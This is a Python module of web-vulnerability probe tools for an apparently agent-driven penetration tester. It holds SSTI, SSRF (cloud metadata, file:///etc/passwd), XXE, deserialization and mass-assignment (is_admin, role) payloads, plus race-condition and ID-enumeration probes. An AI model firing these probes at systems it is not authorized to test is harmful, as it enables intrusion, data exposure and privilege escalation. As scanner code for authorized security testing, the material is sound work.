"""Active input probes: parameter differentials and mass-assignment checks."""

from __future__ import annotations

import hashlib
import json
import re
import threading
from concurrent.futures import ThreadPoolExecutor
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from .base import ToolContext, ToolResult, ToolSpec
from ..util import json_dumps

DEFAULT_PAYLOADS = [
    "redloop-marker-7f3a",
    "'",
    '"',
    "<redloop>",
    "..%2f..%2fredloop",
]

MASS_FIELDS = ["role", "roles", "is_admin", "isAdmin", "tenant_id", "owner_id", "price", "status", "verified"]

SSTI_PAYLOADS = [
    ("jinja2_twig", "{{7*7}}", "49"),
    ("jinja2_mul", "{{7*'7'}}", "7777777"),
    ("freemarker_velocity", "${7*7}", "49"),
    ("erb", "<%= 7*7 %>", "49"),
    ("ruby_haml", "#{7*7}", "49"),
    ("ssti_polyglot", "${{<%[%'\"}}%\\", ""),
]

ORM_FIELDS = [
    "id", "email", "username", "password", "password_hash", "role", "is_admin",
    "tenant_id", "owner_id", "api_key", "token", "secret", "created_at",
    "updated_at", "deleted_at", "internal_notes", "phone", "credit_card", "ssn",
]

SSTI_ERROR_MARKERS = (
    "template", "jinja", "twig", "freemarker", "velocity", "syntax error",
    "unexpected end", "undefinederror", "templatenotfound", "parse error",
    "melon", "erb", "liquid error", "mustache",
)
ORM_ERROR_MARKERS = (
    "unknown column", "no such column", "does not exist", "invalid field",
    "unknown field", "fielderror", "ambiguous", "sql syntax", "sqlite error",
    "column not found", "property not found", "invalid attribute",
)


def _set_query(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    query = [(key, item) for key, item in parse_qsl(parts.query, keep_blank_values=True) if key != name]
    query.append((name, value))
    return urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), parts.fragment))


def _fetch(
    ctx: ToolContext,
    url: str,
    method: str,
    body: Any = None,
    headers: dict[str, str] | None = None,
) -> tuple[str, dict[str, Any]]:
    result = ctx.registry.execute(
        "http_request",
        {"url": url, "method": method, "headers": headers or {}, "body": body, "timeout": 20},
        ctx,
    )
    if result.is_error:
        return result.content, {}
    try:
        data = json.loads(result.content)
        return "", data
    except json.JSONDecodeError:
        return result.content, {}


def build_active_tools() -> list[ToolSpec]:
    def input_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        parameter = str(args.get("parameter") or "").strip()
        if not url or not parameter:
            return ToolResult("url and parameter are required", is_error=True)
        location = str(args.get("location") or "query").lower()
        method = str(args.get("method") or ("GET" if location == "query" else "POST")).upper()
        payloads = [str(item) for item in (args.get("payloads") or DEFAULT_PAYLOADS)][:10]
        results = []
        baseline_url = _set_query(url, parameter, "redloop-baseline") if location == "query" else url
        baseline_body = {parameter: "redloop-baseline"} if location == "body" else None
        error, baseline = _fetch(ctx, baseline_url, method, baseline_body)
        if error:
            return ToolResult(f"baseline failed: {error}", is_error=True)
        base_body = str(baseline.get("body_preview") or "")
        for payload in payloads:
            target_url = _set_query(url, parameter, payload) if location == "query" else url
            body = {parameter: payload} if location == "body" else None
            error, data = _fetch(ctx, target_url, method, body)
            if error:
                results.append({"payload": payload, "error": error[:300]})
                continue
            response_body = str(data.get("body_preview") or "")
            status_changed = data.get("status") != baseline.get("status")
            length_delta = int(data.get("body_bytes") or 0) - int(baseline.get("body_bytes") or 0)
            reflected = payload in response_body
            error_markers = any(
                marker in response_body.lower()
                for marker in ("sql syntax", "syntax error", "stack trace", "exception", "ora-", "postgres", "mysql")
            )
            results.append(
                {
                    "payload": payload,
                    "status": data.get("status"),
                    "status_changed": status_changed,
                    "length_delta": length_delta,
                    "reflected": reflected,
                    "error_markers": error_markers,
                    "evidence_id": data.get("evidence_id"),
                }
            )
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "parameter": parameter,
                    "location": location,
                    "method": method,
                    "baseline_status": baseline.get("status"),
                    "results": results,
                    "differential": any(
                        item.get("status_changed") or item.get("reflected") or item.get("error_markers") or abs(item.get("length_delta") or 0) > 50
                        for item in results
                    ),
                }
            )
        )

    def mass_assignment_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        method = str(args.get("method") or "PATCH").upper()
        fields = [str(item) for item in (args.get("fields") or MASS_FIELDS)][:20]
        body = {field: "redloop_probe" for field in fields}
        error, data = _fetch(ctx, url, method, body)
        if error:
            return ToolResult(f"mass-assignment probe failed: {error}", is_error=True)
        response_body = str(data.get("body_preview") or "")
        accepted = [field for field in fields if field.lower() in response_body.lower()]
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "method": method,
                    "fields_sent": fields,
                    "status": data.get("status"),
                    "accepted_fields_visible": accepted,
                    "evidence_id": data.get("evidence_id"),
                    "differential": bool(accepted) or data.get("status") in {200, 201, 204},
                }
            )
        )

    def state_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        method = str(args.get("method") or "POST").upper()
        if method not in {"POST", "PUT", "PATCH", "DELETE"}:
            return ToolResult("state_probe requires a state-changing method", is_error=True)
        body = args.get("body") or {}
        replays = min(max(int(args.get("replays") or 2), 1), 6)
        concurrent = min(max(int(args.get("concurrent") or 2), 1), 8)
        baseline_error, baseline = _fetch(ctx, url, method, body)
        if baseline_error:
            baseline_error, baseline = _fetch(ctx, url, method, body)
        if baseline_error:
            return ToolResult(f"baseline failed: {baseline_error}", is_error=True)

        def attempt() -> dict[str, Any]:
            error, data = _fetch(ctx, url, method, body)
            return {"error": error[:200] if error else "", "status": data.get("status"), "length": data.get("body_bytes"), "evidence_id": data.get("evidence_id"), "body_hash": hashlib.sha256(str(data.get("body_preview") or "").encode()).hexdigest()[:12]}

        sequential = [attempt() for _ in range(replays)]
        barrier = threading.Barrier(concurrent + 1)

        def parallel_attempt() -> dict[str, Any]:
            barrier.wait()
            return attempt()

        with ThreadPoolExecutor(max_workers=concurrent) as pool:
            futures = [pool.submit(parallel_attempt) for _ in range(concurrent)]
            barrier.wait()
            parallel = [future.result() for future in futures]
        all_results = sequential + parallel
        fingerprints = {(item.get("status"), item.get("length"), item.get("body_hash")) for item in all_results}
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "method": method,
                    "baseline_status": baseline.get("status"),
                    "sequential": sequential,
                    "parallel": parallel,
                    "distinct_outcomes": len(fingerprints),
                    "differential": len(fingerprints) > 1,
                    "evidence_ids": [item.get("evidence_id") for item in all_results if item.get("evidence_id")],
                }
            )
        )

    def ssrf_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        parameter = str(args.get("parameter") or "").strip()
        if not url or not parameter:
            return ToolResult("url and parameter are required", is_error=True)
        location = str(args.get("location") or "query").lower()
        method = str(args.get("method") or ("GET" if location == "query" else "POST")).upper()
        candidates = [
            "http://127.0.0.1:80/",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::1]:80/",
            "file:///etc/passwd",
        ][:6]
        baseline_url = _set_query(url, parameter, "redloop-baseline") if location == "query" else url
        baseline_body = {parameter: "redloop-baseline"} if location == "body" else None
        error, baseline = _fetch(ctx, baseline_url, method, baseline_body)
        if error:
            return ToolResult(f"baseline failed: {error}", is_error=True)
        base_status = baseline.get("status")
        base_length = int(baseline.get("body_bytes") or 0)
        results = []
        for candidate in candidates:
            target_url = _set_query(url, parameter, candidate) if location == "query" else url
            body = {parameter: candidate} if location == "body" else None
            error, data = _fetch(ctx, target_url, method, body)
            if error:
                results.append({"candidate": candidate, "error": error[:200]})
                continue
            response_body = str(data.get("body_preview") or "")
            markers = [
                marker
                for marker in ("root:x:", "127.0.0.1", "metadata", "No such file", "connection refused", "ECONNREFUSED")
                if marker.lower() in response_body.lower()
            ]
            results.append(
                {
                    "candidate": candidate,
                    "status": data.get("status"),
                    "status_changed": data.get("status") != base_status,
                    "length_delta": int(data.get("body_bytes") or 0) - base_length,
                    "markers": markers,
                    "evidence_id": data.get("evidence_id"),
                }
            )
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "parameter": parameter,
                    "location": location,
                    "results": results,
                    "differential": any(item.get("markers") or item.get("status_changed") for item in results),
                }
            )
        )

    def xxe_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        payload = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE redloop [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            "<redloop>&xxe;</redloop>"
        )
        error, data = _fetch(ctx, url, "POST", payload, {"Content-Type": "application/xml"})
        if error:
            return ToolResult(f"XXE probe failed: {error}", is_error=True)
        response_body = str(data.get("body_preview") or "")
        markers = [marker for marker in ("root:x:", "No such file", "DOCTYPE", "entity", "SAXParseException") if marker.lower() in response_body.lower()]
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "status": data.get("status"),
                    "markers": markers,
                    "differential": bool(markers),
                    "evidence_id": data.get("evidence_id"),
                }
            )
        )

    def upload_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        field = str(args.get("field") or "file")
        filename = str(args.get("filename") or "redloop_probe.svg")
        content = str(args.get("content") or '<svg xmlns="http://www.w3.org/2000/svg"><text>redloop</text></svg>')
        boundary = "----redloopboundary7f3a"
        body = (
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\n"
            f"Content-Type: image/svg+xml\r\n\r\n{content}\r\n--{boundary}--\r\n"
        )
        error, data = _fetch(ctx, url, "POST", body, {"Content-Type": f"multipart/form-data; boundary={boundary}"})
        if error:
            return ToolResult(f"upload probe failed: {error}", is_error=True)
        response_body = str(data.get("body_preview") or "")
        accepted = data.get("status") in {200, 201, 202} and (filename in response_body or "url" in response_body.lower())
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "filename": filename,
                    "status": data.get("status"),
                    "accepted": accepted,
                    "response_preview": response_body[:500],
                    "evidence_id": data.get("evidence_id"),
                    "differential": accepted,
                }
            )
        )

    def deserialization_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        payloads = {
            "php": ('application/x-www-form-urlencoded', 'O:8:"stdClass":0:{}'),
            "python-pickle": ("application/octet-stream", "gASVHgAAAAAAAACMB2V4cGxvaXSUjAZzeXN0ZW2Uk5Qu"),
            "java": ("application/x-java-serialized-object", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="),
        }
        results = []
        for name, (content_type, payload) in payloads.items():
            error, data = _fetch(ctx, url, "POST", payload, {"Content-Type": content_type})
            if error:
                results.append({"kind": name, "error": error[:200]})
                continue
            body = str(data.get("body_preview") or "")
            markers = [marker for marker in ("exception", "stack trace", "deserial", "ClassNotFound", "unserialize", "pickle", "InvalidClass") if marker.lower() in body.lower()]
            results.append({"kind": name, "status": data.get("status"), "markers": markers, "evidence_id": data.get("evidence_id")})
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "results": results,
                    "differential": any(item.get("markers") for item in results),
                }
            )
        )

    def id_enumerate(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        template = str(args.get("url") or "").strip()
        if "{id}" not in template:
            return ToolResult("url must contain the {id} placeholder", is_error=True)
        raw_ids = args.get("ids") or "1-20"
        ids: list[str] = []
        if isinstance(raw_ids, list):
            ids = [str(item) for item in raw_ids]
        else:
            for chunk in str(raw_ids).split(","):
                chunk = chunk.strip()
                if not chunk:
                    continue
                if "-" in chunk:
                    start_s, end_s = chunk.split("-", 1)
                    try:
                        start, end = int(start_s), int(end_s)
                    except ValueError:
                        continue
                    if end < start or end - start > 500:
                        continue
                    ids.extend(str(value) for value in range(start, end + 1))
                else:
                    ids.append(chunk)
        requested = len(ids)
        max_ids = min(max(int(args.get("max_ids") or 200), 1), 500)
        if requested > max_ids:
            step = requested / max_ids
            ids = [ids[min(requested - 1, int(index * step))] for index in range(max_ids)]
        if not ids:
            return ToolResult("no ids to enumerate", is_error=True)
        method = str(args.get("method") or "GET").upper()
        if method not in {"GET", "HEAD", "POST", "PUT", "PATCH"}:
            return ToolResult("unsupported method", is_error=True)
        headers = args.get("headers") if isinstance(args.get("headers"), dict) else {}
        identity = str(args.get("identity") or "").strip()
        if identity:
            from .external import _identity_session

            identity_headers, identity_error = _identity_session(ctx, identity)
            if identity_headers is None:
                return ToolResult(f"identity session failed: {identity_error}", is_error=True)
            headers = {**headers, **identity_headers}
        pattern = re.compile(
            str(args.get("pattern") or r"\b(?:FLAG|CTF|flag|ctf|SECRET|secret)\{[^}\r\n]{4,200}\}")
        )
        concurrency = min(max(int(args.get("concurrency") or 4), 1), 8)

        def fetch_one(object_id: str) -> dict[str, Any]:
            url = template.replace("{id}", object_id)
            error, data = _fetch(ctx, url, method, None, headers)
            if error:
                return {"id": object_id, "url": url, "error": error[:300]}
            body = str(data.get("body_preview") or "")
            hits = sorted(set(pattern.findall(body)))[:5]
            markers = [
                marker
                for marker in ("root:x:", "FLAG{", "CTF{", "secret", "exception", "stack trace")
                if marker.lower() in body.lower()
            ]
            return {
                "id": object_id,
                "url": url,
                "status": data.get("status"),
                "length": data.get("body_bytes"),
                "hits": hits,
                "markers": markers,
                "evidence_id": data.get("evidence_id"),
            }

        with ThreadPoolExecutor(max_workers=concurrency) as pool:
            results = list(pool.map(fetch_one, ids))
        statuses = {item.get("status") for item in results if item.get("status") is not None}
        lengths = [int(item.get("length") or 0) for item in results if item.get("length") is not None]
        hits = [item for item in results if item.get("hits") or item.get("markers")]
        interesting = [
            item
            for item in results
            if item.get("hits")
            or item.get("markers")
            or (len(statuses) > 1 and item.get("status") not in {None, max(statuses, key=lambda value: sum(1 for other in results if other.get("status") == value))})
            or (lengths and item.get("length") is not None and abs(int(item["length"]) - sorted(lengths)[len(lengths)//2]) > max(200, sorted(lengths)[len(lengths)//2] * 0.5))
        ]
        return ToolResult(
            json_dumps(
                {
                    "template": template,
                    "requested": requested,
                    "selected": len(ids),
                    "truncated": requested > len(ids),
                    "count": len(results),
                    "statuses": sorted(value for value in statuses if value is not None),
                    "hits": hits,
                    "interesting": interesting[:100],
                    "results": results[:500],
                    "differential": bool(hits or len(statuses) > 1),
                }
            )
        )

    def ssti_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        parameter = str(args.get("parameter") or "").strip()
        if not url or not parameter:
            return ToolResult("url and parameter are required", is_error=True)
        location = str(args.get("location") or "query").lower()
        method = str(args.get("method") or ("GET" if location == "query" else "POST")).upper()
        baseline_url = _set_query(url, parameter, "redloop-baseline") if location == "query" else url
        baseline_body = {parameter: "redloop-baseline"} if location == "body" else None
        error, baseline = _fetch(ctx, baseline_url, method, baseline_body)
        if error:
            return ToolResult(f"baseline failed: {error}", is_error=True)
        base_status = baseline.get("status")
        base_len = int(baseline.get("body_bytes") or 0)
        results = []
        for engine, payload, expected in SSTI_PAYLOADS:
            target_url = _set_query(url, parameter, payload) if location == "query" else url
            body = {parameter: payload} if location == "body" else None
            error, data = _fetch(ctx, target_url, method, body)
            if error:
                results.append({"engine": engine, "payload": payload, "error": error[:200]})
                continue
            response_body = str(data.get("body_preview") or "")
            evaluated = bool(expected) and expected in response_body and expected not in str(baseline.get("body_preview") or "")
            markers = [m for m in SSTI_ERROR_MARKERS if m in response_body.lower()]
            status_changed = data.get("status") != base_status
            length_delta = int(data.get("body_bytes") or 0) - base_len
            results.append(
                {
                    "engine": engine,
                    "payload": payload,
                    "status": data.get("status"),
                    "status_changed": status_changed,
                    "length_delta": length_delta,
                    "evaluated": evaluated,
                    "template_markers": markers,
                    "evidence_id": data.get("evidence_id"),
                }
            )
        detected = sorted({item.get("engine") for item in results if item.get("evaluated")})
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "parameter": parameter,
                    "location": location,
                    "method": method,
                    "baseline_status": base_status,
                    "detected_engines": detected,
                    "results": results,
                    "differential": bool(
                        detected
                        or any(
                            item.get("template_markers")
                            or item.get("status_changed")
                            or abs(int(item.get("length_delta") or 0)) > 40
                            for item in results
                        )
                    ),
                    "evidence_ids": [item["evidence_id"] for item in results if item.get("evidence_id")],
                }
            )
        )

    def orm_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        parameter = str(args.get("parameter") or "").strip()
        if not url or not parameter:
            return ToolResult("url and parameter are required", is_error=True)
        location = str(args.get("location") or "query").lower()
        method = str(args.get("method") or ("GET" if location == "query" else "POST")).upper()
        fields = [str(item) for item in (args.get("fields") or ORM_FIELDS)][:40]
        template = str(args.get("field_template") or "{field}")
        baseline_url = _set_query(url, parameter, "redloop-baseline") if location == "query" else url
        baseline_body = {parameter: "redloop-baseline"} if location == "body" else None
        error, baseline = _fetch(ctx, baseline_url, method, baseline_body)
        if error:
            return ToolResult(f"baseline failed: {error}", is_error=True)
        base_status = baseline.get("status")
        base_len = int(baseline.get("body_bytes") or 0)
        base_body = str(baseline.get("body_preview") or "")
        try:
            base_json = json.loads(base_body)
            base_keys = set(base_json.keys()) if isinstance(base_json, dict) else set()
        except Exception:
            base_keys = set()
        results = []
        hits = []
        for field in fields:
            value = template.replace("{field}", field)
            target_url = _set_query(url, parameter, value) if location == "query" else url
            body = {parameter: value} if location == "body" else None
            error, data = _fetch(ctx, target_url, method, body)
            if error:
                results.append({"field": field, "error": error[:200]})
                continue
            response_body = str(data.get("body_preview") or "")
            markers = [m for m in ORM_ERROR_MARKERS if m in response_body.lower()]
            status_changed = data.get("status") != base_status
            length_delta = int(data.get("body_bytes") or 0) - base_len
            new_keys: list[str] = []
            try:
                parsed = json.loads(response_body)
                if isinstance(parsed, dict):
                    new_keys = sorted(set(parsed.keys()) - base_keys)
            except Exception:
                pass
            interesting = bool(markers or status_changed or new_keys or abs(length_delta) > max(60, base_len * 0.2))
            item = {
                "field": field,
                "status": data.get("status"),
                "status_changed": status_changed,
                "length_delta": length_delta,
                "error_markers": markers,
                "new_json_keys": new_keys,
                "interesting": interesting,
                "evidence_id": data.get("evidence_id"),
            }
            results.append(item)
            if interesting:
                hits.append(item)
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "parameter": parameter,
                    "location": location,
                    "method": method,
                    "baseline_status": base_status,
                    "hits": hits,
                    "results": results,
                    "differential": bool(hits),
                    "evidence_ids": [item["evidence_id"] for item in results if item.get("evidence_id")],
                }
            )
        )

    return [
        ToolSpec(
            name="ssti_probe",
            description="Send template-injection arithmetic/error polyglots to one parameter and report evaluated expressions, engine markers, and differentials with evidence.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "parameter": {"type": "string"},
                    "location": {"type": "string", "enum": ["query", "body"]},
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "PATCH"]},
                },
                "required": ["url", "parameter"],
            },
            handler=ssti_probe,
            action="http",
        ),
        ToolSpec(
            name="orm_probe",
            description="Send candidate ORM/model field names to one filter/search parameter and report error/status/length/JSON-key side channels with evidence.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "parameter": {"type": "string"},
                    "location": {"type": "string", "enum": ["query", "body"]},
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "PATCH"]},
                    "fields": {"type": "array", "items": {"type": "string"}},
                    "field_template": {"type": "string"},
                },
                "required": ["url", "parameter"],
            },
            handler=orm_probe,
            action="http",
        ),
        ToolSpec(
            name="input_probe",
            description="Send baseline and marker payloads to one parameter, then report reflection, status, length, and error differentials with evidence.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "parameter": {"type": "string"},
                    "location": {"type": "string", "enum": ["query", "body"]},
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "PATCH"]},
                    "payloads": {"type": "array", "items": {"type": "string"}},
                },
                "required": ["url", "parameter"],
            },
            handler=input_probe,
            action="http",
        ),
        ToolSpec(
            name="id_enumerate",
            description="Fetch a URL template with {id} across a range/list, compare status/length, and surface objective/flag-like hits with evidence. Seed ranges from observed numeric IDs and check the truncated/selected fields.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "ids": {},
                    "method": {"type": "string", "enum": ["GET", "HEAD", "POST", "PUT", "PATCH"]},
                    "headers": {"type": "object"},
                    "identity": {"type": "string"},
                    "pattern": {"type": "string"},
                    "max_ids": {"type": "integer"},
                    "concurrency": {"type": "integer"},
                },
                "required": ["url"],
            },
            handler=id_enumerate,
            action="http",
        ),
        ToolSpec(
            name="mass_assignment_probe",
            description="Send privilege/billing fields to an in-scope write endpoint and report whether the response accepts or exposes them.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "method": {"type": "string", "enum": ["POST", "PUT", "PATCH"]},
                    "fields": {"type": "array", "items": {"type": "string"}},
                },
                "required": ["url"],
            },
            handler=mass_assignment_probe,
            action="http",
        ),
        ToolSpec(
            name="state_probe",
            description="Replay and race a state-changing request to test idempotency and simultaneous state transitions; returns evidence and distinct outcomes.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "method": {"type": "string", "enum": ["POST", "PUT", "PATCH", "DELETE"]},
                    "body": {},
                    "replays": {"type": "integer"},
                    "concurrent": {"type": "integer"},
                },
                "required": ["url", "method"],
            },
            handler=state_probe,
            action="http",
        ),
        ToolSpec(
            name="ssrf_probe",
            description="Send localhost/metadata/file URL candidates to one parameter and report response differentials and markers.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "parameter": {"type": "string"},
                    "location": {"type": "string", "enum": ["query", "body"]},
                    "method": {"type": "string", "enum": ["GET", "POST", "PUT", "PATCH"]},
                },
                "required": ["url", "parameter"],
            },
            handler=ssrf_probe,
            action="http",
        ),
        ToolSpec(
            name="xxe_probe",
            description="Send an XML external-entity marker to an in-scope parser and report entity/file evidence.",
            parameters={
                "type": "object",
                "properties": {"url": {"type": "string"}},
                "required": ["url"],
            },
            handler=xxe_probe,
            action="http",
        ),
        ToolSpec(
            name="upload_probe",
            description="Upload a benign SVG/HTML marker and report whether the endpoint accepts and exposes a stored file.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "field": {"type": "string"},
                    "filename": {"type": "string"},
                    "content": {"type": "string"},
                },
                "required": ["url"],
            },
            handler=upload_probe,
            action="http",
        ),
        ToolSpec(
            name="deserialization_probe",
            description="Send language-specific serialized markers and report parser/error evidence without executing a gadget chain.",
            parameters={
                "type": "object",
                "properties": {"url": {"type": "string"}},
                "required": ["url"],
            },
            handler=deserialization_probe,
            action="http",
        ),
    ]
